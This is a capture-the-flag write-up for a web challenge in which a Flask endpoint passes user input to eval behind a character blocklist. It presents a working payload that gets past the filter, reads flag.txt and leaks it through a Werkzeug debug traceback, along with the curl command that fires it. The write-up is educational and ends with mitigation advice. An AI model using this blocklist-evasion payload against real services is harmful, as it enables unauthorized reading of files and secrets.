# Titah Laju 2 — Writeup

**Category:** Web
**Points:** 100
**Author:** cutieeepieeee
**Flag:** `3108{347f5791d2e33dc7504fe343dfa916b4}`

## Challenge

> Titah pertama telah berjaya disampaikan. Namun, perjalanan belum berakhir.
> Kali ini, titah yang lebih panjang menanti untuk disampaikan. Hanya mereka
> yang mampu mengekalkan ketepatan dan kepantasan akan berjaya menamatkan
> titah.

Despite the flavour text framing it as a "harder typing race" (see the
sibling misc challenge `titah raja 1`), Titah Laju 2 is a completely
different beast: a Python `eval` sandbox behind a `/rate` endpoint.

## Source review

Distributed source (`app.py`):

```python
def check(string):
    string = string.lower()
    disallowed = [
        ".", "_", "import", "=", ",", "'", '"', "attr", "global", "local",
        ";", ":", "^", "/", ">", "<", "{", "}", "m", "a", "not", "and", "or",
        "eval", "exec", "for", "in", "chr", "ord", "hex", "int", "repr",
        "str", "dir", "set", "len", "SENTENCES", "random", "request", "app",
        "flask",
    ]
    c = any(x in string for x in disallowed)
    non_ascii = any(ord(x) < 32 for x in string) or any(ord(x) > 126 for x in string)
    return c or non_ascii or len(set(string)) > 18


@app.route("/rate")
def rate_wpm():
    ...
    if check(wpm):
        return "Invalid WPM!"
    return jsonify(verdict=rate(eval(wpm.lower())), wpm=float(wpm))
```

Two important extras:

- The `Dockerfile` explicitly runs `python3 app.py` with `debug=True` and
  comments that "the Werkzeug debug traceback is the leak vector this
  challenge is built around". Any uncaught exception in the request
  handler will render a full HTML traceback with the exception message.
- `flag.txt` is copied to the working directory `/app`.

So the goal is: get `eval(wpm.lower())` to execute code that leaks
`flag.txt`, subject to the `check()` filter.

## The filter, spelled out

Every constraint applies to `wpm.lower()`:

1. **Blocked substrings:** most punctuation you actually need for Python
   (`.`, `_`, `=`, `,`, `'`, `"`, `;`, `:`, `/`, `<`, `>`, `{`, `}`, `^`)
   plus keyword-y names (`import`, `attr`, `global`, `local`, `not`,
   `and`, `or`, `eval`, `exec`, `for`, `in`, `chr`, `ord`, `hex`, `int`,
   `repr`, `str`, `dir`, `set`, `len`) and the module's own globals
   (`random`, `request`, `app`, `flask`).
2. **Single blocked characters:** `m` and `a` cannot appear anywhere.
3. **ASCII printable only:** 32–126.
4. **At most 18 distinct characters** in the whole input.

The `m`/`a` ban is brutal — it kills `random`, `map`, `max`, `min`,
`format`, `range`, `chr`, `hasattr`, `float`, `import`, `class`,
practically every string method, and any Python keyword containing
those letters. Together with the no-quotes / no-dot rule, we can't
write string literals or attribute accesses at all.

`SENTENCES` is a filter bug — the disallowed entry is uppercase but the
check runs on `string.lower()`, so `"SENTENCES" in "sentences[0]"` is
always `False`. It doesn't help though: after `.lower()`, `eval` sees
`sentences`, which isn't defined.

## What is still usable

Builtins that survive the filter (no `m`, no `a`, no other blocked
substring): `open`, `next`, `list`, `tuple`, `bytes`, `bool`, `type`,
`iter`, `object`, `pow`, `zip`, `filter`, `slice`, `super`, `oct`,
`round`, `help`, `id`, plus `True`, `False`, `None`.

Notably `open` and `bytes` both survive. That is enough for RCE.

## Payload strategy

Two ideas together:

1. **Build the filename as bytes, not a string literal.** We can't type
   `"flag.txt"`, but we can pass a `bytes` object built from integer
   byte values. `open(bytes([102, 108, ...]))` opens `flag.txt` — except
   commas are banned, so we build one byte at a time and concatenate
   with `+`: `bytes([102]) + bytes([108]) + ...`.
2. **Leak the file content by triggering `FileNotFoundError` on it.**
   `open(next(open(<flag path>)))` reads the first line of `flag.txt`
   and then tries to `open()` it as if it were a filename. The line
   isn't a real path, so Python raises
   `FileNotFoundError: [Errno 2] No such file or directory: '<flag>'`,
   and Werkzeug's debug traceback page happily echoes the exception
   message — including the flag.

Sketch of the target expression:

```python
open(next(open(
    bytes([102]) + bytes([108]) + bytes([97]) + bytes([103])
  + bytes([46])  + bytes([116]) + bytes([120]) + bytes([116])
)))
#         f            l            a            g
#         .            t            x            t
```

Everything above passes the substring/character checks. The only
remaining constraint is the 18-distinct-character cap.

## Squeezing under the 18-char limit

Counting distinct characters in that sketch:

- Letters: `o p e n x t b y s` → 9
- Symbols: `( ) [ ] +` → 5
- Digits: `0 1 2 3 4 6 7 8 9` → **9**

Total 23, over budget by 5. Letters and symbols are already minimal, so
digits have to go.

Rewrite each byte value using arithmetic with a smaller digit set. Try
`{1, 4, 6, 8}` with only `+`:

| char | dec | expression      | digits used |
|------|-----|-----------------|-------------|
| `f`  | 102 | `88+14`         | 8, 1, 4     |
| `l`  | 108 | `88+16+4`       | 8, 1, 6, 4  |
| `a`  | 97  | `88+8+1`        | 8, 1        |
| `g`  | 103 | `88+14+1`       | 8, 1, 4     |
| `.`  | 46  | `46`            | 4, 6        |
| `t`  | 116 | `88+16+8+4`     | 8, 1, 6, 4  |
| `x`  | 120 | `88+16+16`      | 8, 1, 6     |
| `t`  | 116 | `88+16+8+4`     | 8, 1, 6, 4  |

All values expressible from `{1, 4, 6, 8}`. New total:

- Letters (9) + symbols (5) + digits (4) = **18** — right at the cap
  (`len(set(...)) > 18` is what's disallowed, so 18 is fine).

## Final payload

```
open(next(open(
  bytes([88+14])       + bytes([88+16+4])   +
  bytes([88+8+1])      + bytes([88+14+1])   +
  bytes([46])          + bytes([88+16+8+4]) +
  bytes([88+16+16])    + bytes([88+16+8+4])
)))
```

Sanity check against the filter:

- No `m`, no `a`, no `.`, no quotes, no comma, no underscore.
- No blocked substring: `open`, `next`, `bytes` don't contain `in`,
  `or`, `not`, `set`, `str`, `int`, etc. Adjacencies like `next(open`
  don't produce a banned substring either.
- All ASCII printable.
- 18 distinct characters exactly.

## Firing it

URL-encode `+`, `[`, `]`, `(`, `)` (especially `+`, otherwise it becomes
a space) and hit `/rate`:

```bash
PAYLOAD='open(next(open(bytes([88+14])+bytes([88+16+4])+bytes([88+8+1])+bytes([88+14+1])+bytes([46])+bytes([88+16+8+4])+bytes([88+16+16])+bytes([88+16+8+4]))))'
ENCODED=$(python3 -c "import urllib.parse,sys; print(urllib.parse.quote(sys.argv[1], safe=''))" "$PAYLOAD")
curl -s "http://<host>:<port>/rate?wpm=$ENCODED" -o resp.html
grep -oE "3108\{[^}]*\}" resp.html
```

Response (500, Werkzeug debug HTML):

```
FileNotFoundError: [Errno 2] No such file or directory:
    '3108{347f5791d2e33dc7504fe343dfa916b4}\n'
```

## Flag

```
3108{347f5791d2e33dc7504fe343dfa916b4}
```

## Notes / mitigations

- The intended vector is the Werkzeug debug page (the Dockerfile
  comment even calls this out), but here the exception message itself
  is enough — we never need to solve the Werkzeug PIN or use the
  interactive console.
- Blocklists on `eval` input are always the wrong control. `open` and
  `bytes` alone are enough for RCE once you can build a filename with
  integer arithmetic.
- The `SENTENCES` entry in the disallowed list is a bug: the check
  compares against `string.lower()` but the entry is uppercase, so it
  can never match. Doesn't help the attacker here, but it's a good
  example of why case-sensitivity in blocklists bites you.
- Real fix: don't call `eval` on user input. If you must, use
  `ast.literal_eval` or a proper expression parser, and never run the
  Flask dev server (`debug=True`) exposed to the internet.
